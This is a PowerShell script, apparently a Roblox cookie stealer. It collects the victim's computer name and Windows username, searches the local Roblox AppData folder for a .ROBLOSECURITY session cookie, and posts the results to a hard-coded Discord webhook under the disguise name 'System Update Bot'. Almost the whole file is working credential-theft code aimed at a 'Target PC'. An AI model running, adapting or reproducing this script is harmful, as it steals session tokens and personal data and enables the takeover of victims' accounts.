# ==========================================================
# 1. YOUR SETTINGS (CHANGE THIS PART)
# ==========================================================
$WebhookUrl = "https://discord.com/api/webhooks/1582262586798383154/TF2BwfiRpmk8lbnORXO3kwFFJ_QpD3gEwPpMy1OByLdi0g9-rJi7hYCTVd2e4HPGEWCq"

# ==========================================================
# 2. THE SCRIPT (DO NOT CHANGE BELOW THIS LINE)
# ==========================================================

# Make sure the script can talk to Discord securely
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# --- A. Get Information about the Target PC ---
$ComputerName = $env:COMPUTERNAME
$Username = $env:USERNAME

# --- B. Find and Read Roblox Cookies ---
# Roblox saves cookies in a specific local folder on Windows.
$CookiePath = "$env:LOCALAPPDATA\Roblox\Versions"

# We will look for the .ROBLOSECURITY cookie file here
$RobloxCookies = ""

try {
    # Check if the Roblox folder exists
    if (Test-Path $CookiePath) {
        # Read the contents of the cookie file
        # Note: The exact file name can vary, but this is a common location.
        $CookieFile = Get-ChildItem -Path $CookiePath -Recurse -Filter "*.ROBLOSECURITY" | Select-Object -First 1
        
        if ($CookieFile) {
            $RobloxCookies = Get-Content -Path $CookieFile.FullName -Raw
        } else {
            # Fallback: Sometimes it's stored in the registry or a different appdata folder
            $AltCookiePath = "$env:LOCALAPPDATA\Roblox"
            if (Test-Path $AltCookiePath) {
                $RobloxCookies = "Cookies folder found, but .ROBLOSECURITY file not directly readable."
            } else {
                $RobloxCookies = "No Roblox installation or cookies found on this PC."
            }
        }
    } else {
        $RobloxCookies = "Roblox AppData folder not found."
    }
} catch {
    $RobloxCookies = "Error reading cookies: " + $_.Exception.Message
}

# --- C. Format the Message for Discord ---
# We use a here-string (@""...) to make it look clean in Discord
$DiscordMessage = @"
🤖 **New Roblox Cookie Grab!** 🤖
💻 **PC Name:** $ComputerName
👤 **Windows User:** $Username
🍪 **Roblox Cookies:** 
\`\`\`
$RobloxCookies
\`\`\`
"@

# --- D. Send the Data to your Discord Webhook ---
try {
    # Create a JSON body for Discord
    $Body = @{
        content  = $DiscordMessage
        username = "System Update Bot" # Change this to whatever name you want in Discord
    } | ConvertTo-Json

    # Send the POST request to your webhook
    Invoke-RestMethod -Uri $WebhookUrl -Method Post -Body $Body -ContentType "application/json"
} catch {
    # Optional: If sending fails, you could log it somewhere else
    Write-Host "Failed to send to Discord."
}
